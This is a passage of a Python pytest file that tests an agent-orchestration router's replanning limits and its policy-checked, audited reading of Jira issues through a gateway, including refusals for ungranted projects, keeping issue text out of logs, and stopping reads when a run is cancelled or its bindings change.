    document = yaml.safe_load(trusted.read_text(encoding="utf-8"))
    document["version"] = "99"
    document["limits"]["max_retries"] = 0
    _yaml(trusted, document)
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.plan is not None and result.plan.limits.max_retries == 0
    assert result.status == "blocked"
    assert _nodes(result) == ["classify", "plan", "locate-greet", "replan"]
    assert "the policy allows no other planner to be asked" in result.blockers[0].message
    assert result.answer is not None and "FOUND-GREET" in result.answer.text


def test_a_planner_is_asked_again_only_where_the_contract_says(tmp_path: Path) -> None:
    """A dispatch of the planner asked again is read only in an execute run, after a plan of
    readers whose dispatches ended and before the work of the plan it made; each plan is the
    last dispatch's of its planner node (ADR 0025)."""
    here = _pilot(tmp_path)
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    document = result.model_dump(mode="json")
    runs = document["agent_runs"]
    again = next(one for one in runs if one["node"] == "replan")
    final = next(one for one in runs if one["node"] == "reassess")
    reader = next(one for one in runs if one["node"] == "locate-greet")

    def costed(agent_runs: list[dict[str, Any]]) -> dict[str, Any]:
        parsed = [AgentRun.parse(one) for one in agent_runs]
        return {
            **document,
            "agent_runs": agent_runs,
            "cost": CostSummary.of(parsed).model_dump(mode="json"),
        }

    # Another planning after the work was assessed, on the model that investigated.
    later = {
        **again,
        "agent_run_id": "arun_" + "d" * 32,
        "attempt": 2,
        "model": reader["model"],
        "fallback_of": again["agent_run_id"],
        "started_at": final["finished_at"],
        "finished_at": final["finished_at"],
    }
    with pytest.raises(ValidationError, match="before the work of the plan it made"):
        TaskResult.parse(costed([*runs, later]))
    # The planner asked again before its readers ended.
    early = [
        {**one, "started_at": reader["started_at"]} if one["node"] == "replan" else one
        for one in runs
    ]
    with pytest.raises(ValidationError, match="only once the plan of readers ended"):
        TaskResult.parse(costed(early))
    # A failed planner before the one whose plan it is: credited to the failed one, it is not.
    failed = {
        **again,
        "agent_run_id": "arun_" + "e" * 32,
        "model": reader["model"],
        "state": "failed",
        "error": {"code": "quota_exhausted", "message": "quota exhausted", "retryable": False},
        "started_at": reader["finished_at"],
        "finished_at": reader["finished_at"],
    }
    second = {**again, "attempt": 2, "fallback_of": failed["agent_run_id"]}
    fell = [failed if one["node"] == "replan" else one for one in runs]
    fell.insert(fell.index(failed) + 1, second)
    TaskResult.parse(costed(fell))
    wrong = {**document["plan"], "origin": {"source": "model", "model": "gpt-codex"}}
    with pytest.raises(ValidationError, match="last dispatch of 'replan'"):
        TaskResult.parse({**costed(fell), "plan": wrong})
    # A node of its plans named as the planner asked again.
    renamed = [{**one, "node": "replan"} if one["node"] == "locate-greet" else one for one in runs]
    looked = document["investigation"]
    with pytest.raises(ValidationError, match="has no plan node 'replan'"):
        TaskResult.parse(
            {
                **costed(renamed),
                "investigation": {
                    **looked,
                    "nodes": [{**looked["nodes"][0], "id": "replan"}],
                },
            }
        )
    # A run whose one plan writes, and a plan-only run, never ask a planner again.
    one_stage = [one for one in runs if one["node"] != "locate-greet"]
    with pytest.raises(ValidationError, match="only after a plan of readers"):
        TaskResult.parse({**costed(one_stage), "investigation": None})
    planned = json.loads((VALID / "TaskResult" / "plan-completed.json").read_text())
    for one in planned["agent_runs"]:
        if one["node"] == "plan":
            one["node"] = "replan"
    with pytest.raises(ValidationError, match="only an execute run asks a planner again"):
        TaskResult.parse(planned)


def _codex_plans(answer: dict[str, Any]) -> dict[str, Any]:
    """Codex's answer to a planner's question."""
    return {
        "seen": "PlanProposal",
        "out": [
            clients.CODEX_STARTED,
            clients.CODEX_TURN,
            clients.codex_item("agent_message", text=json.dumps(answer)),
            clients.codex_done(),
        ],
    }


@pytest.mark.parametrize(
    ("end", "again"),
    [("uncertain", NAME), ("uncertain", LOCATE), ("unlaunched", NAME), ("reported", NAME)],
)
def test_a_planner_whose_end_is_not_known_is_not_replaced(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, end: str, again: dict[str, Any]
) -> None:
    """The planner asked again breaks after its launch, is held and never launched, or its
    client reports an end nobody knows: no other planner is asked, whatever it would plan, and
    the run ends blocked with the readers' answer (ADR 0025). The gate would turn down a
    fallback from such an end."""
    adapters = {"claude-code": lambda: _Raising("replan")} if end == "uncertain" else {}
    here = _pilot(
        tmp_path,
        registry=_codex_asked_too("planner"),
        codex_says=(_codex_plans(again),),
        adapters=adapters,
    )
    if end == "unlaunched":
        launch = here.budgets.launch

        def refused(run_id: str, agent_run_id: str, now: Any) -> Any:
            if agent_run_id == attempt_id(run_id, "replan", 1):
                raise OSError("the ledger could not mark it launched")
            return launch(run_id, agent_run_id, now)

        monkeypatch.setattr(here.budgets, "launch", refused)
    if end == "reported":
        dispatch = here.executor._dispatch

        def unknown(run: Any, refreshed: Any, entry: Any, task: Any, asked: Any) -> Any:
            outcome = dispatch(run, refreshed, entry, task, asked)
            if task.run.node != "replan":
                return outcome
            return replace(outcome, run=executing._uncertain(outcome.run))

        monkeypatch.setattr(here.executor, "_dispatch", unknown)
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    asked = [one for one in result.agent_runs if one.node == "replan"]
    assert [one.state for one in asked] == ["cancelled" if end == "unlaunched" else "uncertain"]
    assert result.status == "blocked"
    assert _nodes(result) == ["classify", "plan", "locate-greet", "replan"]
    assert result.blockers[0].code == "router_error"
    assert "no other planner is asked" in result.blockers[0].message
    assert result.answer is not None and "FOUND-GREET" in result.answer.text
    assert TaskResult.recorded(result.model_dump(mode="json")) == result


def test_a_planner_is_held_to_the_policy_as_it_is_when_it_is_asked(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The policy's retries are lowered to none after planning chose the next planner and
    before it is held: it is not asked (ADR 0025)."""
    here = _pilot(
        tmp_path,
        again={"contract_version": "1", "nodes": []},
        registry=_codex_asked_too("planner"),
        codex_says=(_codex_plans(LOCATE),),
    )
    asker = here.executor._asker

    def lowered(run: Any, node: str) -> Any:
        ask = asker(run, node)

        def asked(model: str, question: Any, replaces: str | None, /, **options: Any) -> Any:
            if node == "replan" and replaces is not None:
                trusted = here.directory / TRUSTED_POLICY_FILE
                document = yaml.safe_load(trusted.read_text(encoding="utf-8"))
                document["version"] = "99"
                document["limits"]["max_retries"] = 0
                _yaml(trusted, document)
            return ask(model, question, replaces, **options)

        return asked

    monkeypatch.setattr(here.executor, "_asker", lowered)
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert [one.model.registry_id for one in result.agent_runs if one.node == "replan"] == [
        "claude-sonnet"
    ]
    assert result.status == "blocked"
    assert "the policy allows no other planner to be asked" in result.blockers[0].message


def test_each_planning_stage_is_held_to_its_dispatches(tmp_path: Path) -> None:
    """A planning stage, ``plan`` as ``replan``: at most two planners, the second a fallback
    of the first on another model, each ended before the work of the plan it made began, the
    plan the last one's, which says when it ran; and a planner is asked again only after every
    node of the plan of readers ended with a dispatch that succeeded (ADR 0025)."""

    def costed(document: dict[str, Any], agent_runs: list[dict[str, Any]]) -> dict[str, Any]:
        parsed = [AgentRun.parse(one) for one in agent_runs]
        return {
            **document,
            "agent_runs": agent_runs,
            "cost": CostSummary.of(parsed).model_dump(mode="json"),
        }

    def finished(base: Path, **more: Any) -> dict[str, Any]:
        here = _pilot(base, **more)
        submitted = here.served.submit(here.request(ASKED))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
        assert result.status == "completed", (result.blockers, result.error)
        return result.model_dump(mode="json")

    def one(runs: list[dict[str, Any]], node: str) -> dict[str, Any]:
        return next(run for run in runs if run["node"] == node)

    # One stage: a fallback of the planner after the work it planned was assessed.
    document = finished(tmp_path / "one", first=NAME)
    runs = document["agent_runs"]
    codex = next(run for run in runs if run["model"]["registry_id"] == "gpt-codex")
    planned, final = one(runs, "plan"), one(runs, "reassess")
    late = {
        **planned,
        "agent_run_id": "arun_" + "a" * 32,
        "attempt": 2,
        "model": codex["model"],
        "fallback_of": planned["agent_run_id"],
        "started_at": final["finished_at"],
        "finished_at": final["finished_at"],
    }
    with pytest.raises(ValidationError, match="'plan' ends before the work of the plan it made"):
        TaskResult.parse(costed(document, [*runs, late]))

    # Two stages.
    document = finished(tmp_path / "two")
    runs = document["agent_runs"]
    planned, again, final = one(runs, "plan"), one(runs, "replan"), one(runs, "reassess")
    codex = next(run for run in runs if run["model"]["registry_id"] == "gpt-codex")
    # The investigation credited to a planner asked after the work.
    looked = {**document["investigation"], "origin": {"source": "model", "model": "gpt-codex"}}
    late = {
        **planned,
        "agent_run_id": "arun_" + "a" * 32,
        "attempt": 2,
        "model": codex["model"],
        "fallback_of": planned["agent_run_id"],
        "started_at": final["finished_at"],
        "finished_at": final["finished_at"],
    }
    with pytest.raises(ValidationError, match="'plan' ends before the work of the plan it made"):
        TaskResult.parse({**costed(document, [*runs, late]), "investigation": looked})
    # The plan credited to a fallback that ran after the work, with or without its start.
    later = {
        **again,
        "agent_run_id": "arun_" + "c" * 32,
        "attempt": 2,
        "model": codex["model"],
        "fallback_of": again["agent_run_id"],
        "started_at": final["finished_at"],
        "finished_at": final["finished_at"],
    }
    credited = {**document["plan"], "origin": {"source": "model", "model": "gpt-codex"}}
    with pytest.raises(ValidationError, match="'replan' ends before the work of the plan it made"):
        TaskResult.parse({**costed(document, [*runs, later]), "plan": credited})
    # A finish stands in for a missing start; a planner that succeeded says both.
    failed = {
        **later,
        "started_at": None,
        "state": "failed",
        "error": {"code": "internal", "message": "the planner failed", "retryable": False},
    }
    with pytest.raises(ValidationError, match="'replan' ends before the work of the plan it made"):
        TaskResult.parse(costed(document, [*runs, failed]))
    unsaid = [{**run, "started_at": None} if run is again else run for run in runs]
    with pytest.raises(ValidationError, match="'replan' that succeeded says when it ran"):
        TaskResult.parse(costed(document, unsaid))
    # Three planners in one stage, or a second on the same model that replaces none.
    more = [
        {
            **again,
            "agent_run_id": "arun_" + str(number) * 32,
            "attempt": number,
            "started_at": again["finished_at"],
            "finished_at": again["finished_at"],
        }
        for number in (2, 3)
    ]
    with pytest.raises(ValidationError, match="at most 2 planners"):
        TaskResult.parse(costed(document, [*runs, *more]))
    named = {**more[0], "fallback_of": again["agent_run_id"]}
    for second in (more[0], named, {**more[0], "model": codex["model"]}):
        with pytest.raises(
            ValidationError, match="fallback of the one before it, on another model"
        ):
            TaskResult.parse(costed(document, [*runs, second]))
    # A reader whose last dispatch failed before the planner was asked again.
    reader = one(runs, "locate-greet")
    failed = {
        **reader,
        "agent_run_id": "arun_" + "d" * 32,
        "attempt": 2,
        "started_at": reader["finished_at"],
        "state": "failed",
        "error": {"code": "internal", "message": "the reader failed", "retryable": False},
    }
    with pytest.raises(ValidationError, match="no last dispatch that succeeded"):
        TaskResult.parse(costed(document, [*runs, failed]))

    # Readers only, the planner asked again adding none: a node of theirs that never ran.
    document = finished(tmp_path / "answer", again=LOCATE)
    nodes = document["plan"]["nodes"]
    unrun = {**nodes[0], "id": "precheck"}
    plan = {**document["plan"], "nodes": [unrun, {**nodes[0], "depends_on": ["precheck"]}]}
    blocked = {
        **document,
        "status": "blocked",
        "plan": plan,
        "blockers": [{"code": "no_eligible_model", "message": "no second plan"}],
    }
    with pytest.raises(ValidationError, match="no last dispatch that succeeded"):
        TaskResult.parse(blocked)


# --- the issue a request names, read at intake (ADR 0028) -------------------------------------

#: What the stand-in's issues say, wherever they say it: where it turns up, their words went.
ISSUE_MARK = "WORDS-OF-THE-ISSUE-7f3a"
#: Every child profile and the router's own: the readers read through the person's gateway.
READING = ["router", "planner", "reviewer", "worker"]


def _issue(key: str, *, answered: str | None = None) -> dict[str, Any]:
    """An issue as the Atlassian server's ``getJiraIssue`` answers it; ``answered``: the key it
    says it is instead (an issue moved to another project)."""
    return {
        "key": answered or key,
        "fields": {
            "summary": f"Report the state of the disks {ISSUE_MARK}",
            "description": f"Say which disks are nearly full. {ISSUE_MARK}",
            "issuetype": {"name": "Task"},
            "status": {"name": "In Progress"},
            "updated": "2026-12-07T10:00:00.000+0100",
        },
    }


def _jira(issues: dict[str, Any]) -> dict[str, dict[str, Any]]:
    """The person's gateway with a stand-in Jira that answers these issues by their keys."""

    def get(arguments: dict[str, Any]) -> Any:
        found = issues.get(arguments.get("issueIdOrKey"))
        if found is None:
            return ValueError("Issue does not exist or you do not have permission to see it.")
        return found

    return {**PERSON, "jira": {"getJiraIssue": get}}


def _readers(**reader: Any) -> Callable[[dict[str, Any]], None]:
    """Local bindings that name a Jira reader on the person's gateway (ADR 0028)."""

    def bound(bindings: dict[str, Any]) -> None:
        bindings["context"] = {
            "jira": [
                {
                    "endpoint": "own-gateway",
                    "tool": "jira__getJiraIssue",
                    "arguments": {"cloudId": "acme.atlassian.net"},
                    "projects": ["*"],
                    **reader,
                }
            ]
        }

    return bound


def _reading(tmp_path: Path, url: str, **more: Any) -> Machine:
    """An installation whose router reads Jira through the person's gateway, whose planner
    plans one writer and whose classifier claims low."""
    return machine(
        tmp_path,
        writes={"docs/a.md": "Alpha has a typo: the.\n"},
        plan=_plan(_writer("write", "WRITE: put the word in docs/a.md.")),
        person=url,
        person_profiles=READING,
        **({"bound": _readers()} | more),
    )


def _calls(here: Machine) -> list[dict[str, Any]]:
    log = here.state / AUDIT_FILE
    if not log.exists():
        return []
    return [json.loads(line) for line in log.read_text(encoding="utf-8").splitlines()]


def _shown(here: Machine, planner: bool) -> list[str]:
    """What the router's own questions showed: the planner's, or the classifiers' (the request
    and the diff)."""
    return [
        one["input"] or ""
        for one in _clients_started(here)
        if "dontAsk" in one["arguments"] and ("claude-sonnet-5-5" in one["arguments"]) == planner
    ]


@pytest.mark.parametrize("mode", ["execute", "plan"])
@pytest.mark.parametrize(
    ("text", "issue"),
    [(None, "OPS-7"), ("What is the status of OPS-7?", None)],
    ids=["the-key-alone", "words-that-name-it"],
)
def test_a_request_that_names_an_issue_runs_with_the_issue_read_through_the_broker(
    tmp_path: Path, mode: str, text: str | None, issue: str | None
) -> None:
    """``autoroute OPS-7`` and "what is the status of OPS-7?" run as the session would: the
    router reads the issue at intake through the run's broker, as its own profile, on record,
    and the classifier and the planner are shown it (ADR 0028)."""
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        submitted = here.served.submit(here.request(text, mode=mode, issue=issue))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    if mode == "plan":
        assert result.plan is not None and result.patch is None
    else:
        assert result.patch is not None
    # Read once, on the reader's site, with its fixed arguments.
    assert (
        person.calls.count(
            ("jira__getJiraIssue", {"cloudId": "acme.atlassian.net", "issueIdOrKey": "OPS-7"})
        )
        == 1
    )
    # On record as the router's own call of the run: made, and what came of it.
    reads = [one for one in _calls(here) if one["profile"] == "router"]
    assert [one["outcome"] for one in reads] == ["dispatched", "ok"]
    assert {
        (one["call_id"], one["run_id"], one["agent_run_id"], one["tool"], one["endpoint"])
        for one in reads
    } == {(reads[0]["call_id"], submitted.run_id, None, "jira__getJiraIssue", "own-gateway")}
    # The classifier and the planner were shown it, and the risk is the claim's: the context
    # holds what the request names.
    assert any(ISSUE_MARK in shown for shown in _shown(here, planner=False))
    assert [ISSUE_MARK in shown for shown in _shown(here, planner=True)] == [True]
    assert result.risk is not None and result.risk.effective.risk == "low"


def test_an_issue_outside_the_grant_is_refused_and_nothing_of_it_is_kept(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    """An issue of a project the run was not granted is refused with the reason, before it is
    asked for; one that answers as another project's (moved there) is refused after, and
    nothing it said is in the refusal, the ledger, the log of calls or the logs (ADR 0028)."""
    moved = _issue("OPS-9", answered="SEC-4")
    person = gateway(_jira({"OPS-9": moved, "SEC-1": _issue("SEC-1")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path / "machine", url)
        with caplog.at_level(logging.DEBUG):
            other = here.served.submit(here.request(None, key="key-0001", issue="SEC-1"))
            here.run(other.run_id)
            asked = list(person.calls)
            gone = here.served.submit(here.request(None, key="key-0002", issue="OPS-9"))
            here.run(gone.run_id)
            # Named in words, as "what is the status of …?" names it: the same refusals.
            worded = here.served.submit(here.request("What is SEC-1 about?", key="key-0003"))
            here.run(worded.run_id)
            asked_worded = list(person.calls)
            moved_worded = here.served.submit(here.request("Is OPS-9 done?", key="key-0004"))
            here.run(moved_worded.run_id)
            # Not the first the words name, and held all the same.
            before = len(person.calls)
            second = here.served.submit(here.request("Do OPS-7 as SEC-1 was.", key="key-0005"))
            here.run(second.run_id)
            asked_second = person.calls[before:]
            second_moved = here.served.submit(here.request("Do OPS-7 as OPS-9.", key="key-0006"))
            here.run(second_moved.run_id)
            runs = (other, gone, worded, moved_worded, second, second_moved)
            refused = [here.served.result(one.run_id) for one in runs]
            status = [here.served.status(one.run_id) for one in runs]
    assert [one.status for one in refused] == ["failed"] * 6
    assert [one.error.code for one in refused if one.error] == ["policy_denied"] * 6
    not_granted = (
        "the request names an issue of Jira project SEC, which this project was not granted"
    )
    moved_away = (
        "the request names OPS-9, which is not this project's to read: the answer is of an "
        "issue the project was not granted: withheld"
    )
    assert [one.error.message for one in refused if one.error] == [
        not_granted,
        moved_away,
        not_granted,
        moved_away,
        not_granted,
        moved_away,
    ]
    assert [one for one in asked_second if one[0] == "jira__getJiraIssue"] == []
    assert asked == [] and asked_worded == person.calls[: len(asked_worded)]
    assert [one for one in asked_worded if one[1].get("issueIdOrKey") == "SEC-1"] == []
    assert ("jira__getJiraIssue", {"cloudId": "acme.atlassian.net", "issueIdOrKey": "OPS-9"}) in (
        person.calls
    )
    # Nothing of what it said: in no file under the machine (the ledger, the log of calls, the
    # run's directories), the results, the status, or the logs.
    marker = ISSUE_MARK.encode()
    holding = [
        path
        for path in (tmp_path / "machine").rglob("*")
        if path.is_file() and not path.is_symlink() and marker in path.read_bytes()
    ]
    assert holding == []
    shown = "".join(one.model_dump_json() for one in [*refused, *status])
    assert ISSUE_MARK not in shown + caplog.text
    assert not [one for one in _clients_started(here)]


def test_a_request_that_names_an_issue_without_readers_is_refused_with_what_to_configure(
    tmp_path: Path,
) -> None:
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url, bound=lambda bindings: None)
        submitted = here.served.submit(here.request(None, issue="OPS-7"))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert result.error.message.endswith(
        "no context readers to read it with: name a Jira reader under `context` in the local "
        "bindings (docs/configuration.md)"
    )
    assert person.calls == []


def test_an_issue_of_a_project_no_reader_reads_is_read_nowhere(tmp_path: Path) -> None:
    """A key is read on the one site that reads its project, or on none: never guessed at on
    another (ADR 0028)."""
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url, bound=_readers(projects=["DEV"]))
        named = here.served.submit(here.request(None, key="key-0001", issue="OPS-7"))
        here.run(named.run_id)
        worded = here.served.submit(here.request("What is the status of OPS-7?", key="key-0002"))
        here.run(worded.run_id)
        results = [here.served.result(one.run_id) for one in (named, worded)]
    assert results[0].status == "failed" and results[0].error is not None
    assert results[0].error.message == (
        "the request names an issue of Jira project OPS, and no Jira reader of this "
        "installation reads that project's issues"
    )
    # Named in the words only, the same: the words name the issue the request is about.
    assert results[1].error is not None and results[1].error.message == results[0].error.message
    assert person.calls == []


def test_an_issue_that_cannot_be_read_leaves_the_context_incomplete(tmp_path: Path) -> None:
    """Not found, or its site down: the request goes on at high risk when its words say more,
    and is refused, saying why, when the key is all it is (ADR 0015, ADR 0028)."""
    person = gateway(_jira({}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        named = here.served.submit(here.request(None, key="key-0001", issue="OPS-404"))
        here.run(named.run_id)
        worded = here.served.submit(here.request("What is the status of OPS-404?", key="key-0002"))
        here.run(worded.run_id)
        results = [here.served.result(one.run_id) for one in (named, worded)]
    assert results[0].status == "failed" and results[0].error is not None
    assert results[0].error.message == (
        "the issue the request names could not be put in the context (unavailable), and the "
        "request says nothing else"
    )
    assert results[1].risk is not None and results[1].risk.effective.risk == "high"
    read = [one[1]["issueIdOrKey"] for one in person.calls if one[0] == "jira__getJiraIssue"]
    assert read == ["OPS-404", "OPS-404"]


def test_a_context_that_cannot_be_put_on_record_is_not_read(tmp_path: Path) -> None:
    """The log of calls cannot be opened: nothing is read, and the run is refused saying why."""
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        (here.state / AUDIT_FILE).mkdir(parents=True)
        submitted = here.served.submit(here.request(None, issue="OPS-7"))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert result.error.message == (
        "the context cannot be read: the log of tool calls cannot be opened, and nothing is "
        "read that is not on record"
    )
    assert person.calls == []


def test_a_run_cancelled_during_a_read_reads_nothing_more(tmp_path: Path) -> None:
    """Cancelled while its issue is read: the broker's terms are the run's, and the issue it
    links to is not asked for (ADR 0028)."""
    cancel = threading.Event()
    first = _issue("OPS-7")
    first["fields"]["parent"] = {"key": "OPS-8", "fields": {"summary": "The parent"}}
    issues = {"OPS-7": first, "OPS-8": _issue("OPS-8")}

    def get(arguments: dict[str, Any]) -> Any:
        cancel.set()
        return issues.get(arguments.get("issueIdOrKey")) or ValueError("Issue does not exist.")

    person = gateway({**PERSON, "jira": {"getJiraIssue": get}}, deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        submitted = here.served.submit(here.request(None, issue="OPS-7"))
        here.run(submitted.run_id, cancel)
        result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert result.error.code == "cancelled"
    read = [one[1]["issueIdOrKey"] for one in person.calls if one[0] == "jira__getJiraIssue"]
    assert read == ["OPS-7"]
    assert not _clients_started(here)


def test_a_run_cancelled_while_its_context_is_read_ends_cancelled(tmp_path: Path) -> None:
    """Its reads are refused once it is cancelled: that is no refusal of what it names."""
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        submitted = here.served.submit(here.request(None, issue="OPS-7"))
        cancel = threading.Event()
        cancel.set()
        here.run(submitted.run_id, cancel)
        result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert result.error.code == "cancelled"
    assert person.calls == []


@pytest.mark.parametrize("transport", ["sse", "streamable_http"])
def test_what_an_endpoint_answers_is_in_no_log_whatever_its_transport(
    tmp_path: Path, caplog: pytest.LogCaptureFixture, transport: str
) -> None:
    """The MCP SDK logs every message an endpoint sends, whole, before the broker holds it to
    anything: those records are written without the message (ADR 0028)."""
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    served = sse if transport == "sse" else http
    with served(person, None) as url:

        def bound(bindings: dict[str, Any]) -> None:
            _readers()(bindings)
            bindings["endpoints"][0]["transport"] = transport

        here = _reading(tmp_path, url, bound=bound)
        with caplog.at_level(logging.DEBUG):
            submitted = here.served.submit(here.request(None, issue="OPS-7"))
            here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert [ISSUE_MARK in shown for shown in _shown(here, planner=True)] == [True]
    # The router's records: the stand-in gateway serves in this process, and logs its own.
    written = "\n".join(
        caplog.handler.format(record)
        for record in caplog.records
        if not record.name.startswith(("mcp.server", "sse_starlette", "uvicorn"))
    )
    assert ISSUE_MARK not in written
    assert "withheld (what an endpoint sends or is sent is not logged)" in written


@pytest.mark.parametrize("projects", [["OPS"], ["*"]], ids=["a-list", "every-project"])
def test_an_issue_answered_as_another_granted_one_is_left_out_under_any_grant(
    tmp_path: Path, projects: list[str]
) -> None:
    """Moved within what the project was granted: not the issue asked, so not read, and no
    refusal of what the project may read, whichever form the grant takes (ADR 0028)."""
    person = gateway(_jira({"OPS-9": _issue("OPS-9", answered="OPS-10")}), deferred=True)
    with http(person, None) as url:
        here = _reading(
            tmp_path / "machine",
            url,
            grant={"jira_projects": projects},
            context={"jira_projects": projects},
        )
        alone = here.served.submit(here.request(None, key="key-0001", issue="OPS-9"))
        here.run(alone.run_id)
        worded = here.served.submit(here.request("Is OPS-9 done?", key="key-0002"))
        here.run(worded.run_id)
        results = [here.served.result(one.run_id) for one in (alone, worded)]
    assert results[0].error is not None and results[0].error.message == (
        "the issue the request names could not be put in the context (unavailable), and the "
        "request says nothing else"
    )
    # It goes on without the issue, at high risk.
    assert results[1].error is None
    assert results[1].risk is not None and results[1].risk.effective.risk == "high"
    assert not any(ISSUE_MARK in shown for shown in _shown(here, planner=False))
    marker = ISSUE_MARK.encode()
    assert not [
        path
        for path in (tmp_path / "machine").rglob("*")
        if path.is_file() and not path.is_symlink() and marker in path.read_bytes()
    ]


def test_a_project_that_may_not_read_its_sources_still_runs_on_its_words(
    tmp_path: Path,
) -> None:
    """The sources hold more than the project's ceiling: none is read, and a request is read
    from the person's words, as without readers; the issue it names is missing (ADR 0028)."""
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url, grant={"source_sensitivity": "confidential"})
        plain = here.served.submit(here.request("Fix the typo in docs/a.md.", key="key-0001"))
        here.run(plain.run_id)
        worded = here.served.submit(here.request("Fix OPS-7 in docs/a.md.", key="key-0002"))
        here.run(worded.run_id)
        alone = here.served.submit(here.request(None, key="key-0003", issue="OPS-7"))
        here.run(alone.run_id)
        results = [here.served.result(one.run_id) for one in (plain, worded, alone)]
    assert results[0].status == "completed", (results[0].blockers, results[0].error)
    assert results[0].risk is not None and results[0].risk.effective.risk == "low"
    # The issue its words name is missing: it goes on at high risk.
    assert results[1].error is None
    assert results[1].risk is not None and results[1].risk.effective.risk == "high"
    assert results[2].error is not None and results[2].error.message == (
        "the issue the request names could not be put in the context (ineligible_data), and "
        "the request says nothing else"
    )
    assert person.calls == []


def test_a_request_that_reads_nothing_does_not_wait_on_the_log_of_calls(tmp_path: Path) -> None:
    """Readers named, OpenViking not, and no issue named: nothing is read, and a log of calls
    that cannot be opened is no reason to refuse it (ADR 0028)."""
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        (here.state / AUDIT_FILE).mkdir(parents=True)
        submitted = here.served.submit(here.request("Fix the typo in docs/a.md."))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert person.calls == []


def test_a_reader_is_not_used_after_its_bindings_changed(tmp_path: Path) -> None:
    """The local bindings change while the issue is read: the run is refused before anything
    else is read with what they named, its linked issue included (ADR 0028)."""
    changing: list[Path] = []
    first = _issue("OPS-7")
    first["fields"]["parent"] = {"key": "OPS-8", "fields": {"summary": "The parent"}}
    issues = {"OPS-7": first, "OPS-8": _issue("OPS-8")}

    def get(arguments: dict[str, Any]) -> Any:
        if changing:
            # The operator names the site's other cloud while the router reads.
            path = changing.pop()
            document = yaml.safe_load(path.read_text(encoding="utf-8"))
            document["context"]["jira"][0]["arguments"]["cloudId"] = "other.atlassian.net"
            _yaml(path, document)
        return issues.get(arguments.get("issueIdOrKey")) or ValueError("Issue does not exist.")

    person = gateway({**PERSON, "jira": {"getJiraIssue": get}}, deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        changing.append(here.directory / BINDINGS_FILE)
        submitted = here.served.submit(here.request(None, issue="OPS-7"))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert result.error.message == (
        "the context cannot be read: the local bindings changed while it was read, and a "
        "reader is used only with the endpoint it was named with; submit the request again"
    )
    read = [one[1] for one in person.calls if one[0] == "jira__getJiraIssue"]
    assert read == [{"cloudId": "acme.atlassian.net", "issueIdOrKey": "OPS-7"}]


def test_a_read_is_not_made_when_the_bindings_changed_before_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Taken, then changed before the first read (the site's fixed arguments alone, with the
    endpoint as it was): nothing is read with either (ADR 0028)."""
    changing: list[Path] = []
    terms = executing._Intake.terms

    def asked(self: Any) -> Any:
        # Asked before the first read: the operator names the site's other cloud now.
        if changing:
            path = changing.pop()
            document = yaml.safe_load(path.read_text(encoding="utf-8"))
            document["context"]["jira"][0]["arguments"]["cloudId"] = "other.atlassian.net"
            _yaml(path, document)
        return terms(self)

    monkeypatch.setattr(executing._Intake, "terms", asked)
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        changing.append(here.directory / BINDINGS_FILE)
        submitted = here.served.submit(here.request(None, issue="OPS-7"))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert not changing
    assert result.status == "failed" and result.error is not None
    assert "the local bindings changed while it was read" in result.error.message
    assert [one for one in person.calls if one[0] == "jira__getJiraIssue"] == []


def test_a_reader_changed_as_its_call_is_admitted_is_not_used(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The site's fixed arguments change after the check before the read, and the endpoint
    stays as it was: the call is held to the bindings its admission read, and is not made
    (ADR 0028)."""
    changing: list[Path] = []
    made = executing._Intake._broker

    def broker(self: Any) -> Any:
        # As the supervisor opens the run's broker, the operator names the site's other cloud.
        if changing:
            path = changing.pop()
            document = yaml.safe_load(path.read_text(encoding="utf-8"))
            document["context"]["jira"][0]["arguments"]["cloudId"] = "other.atlassian.net"
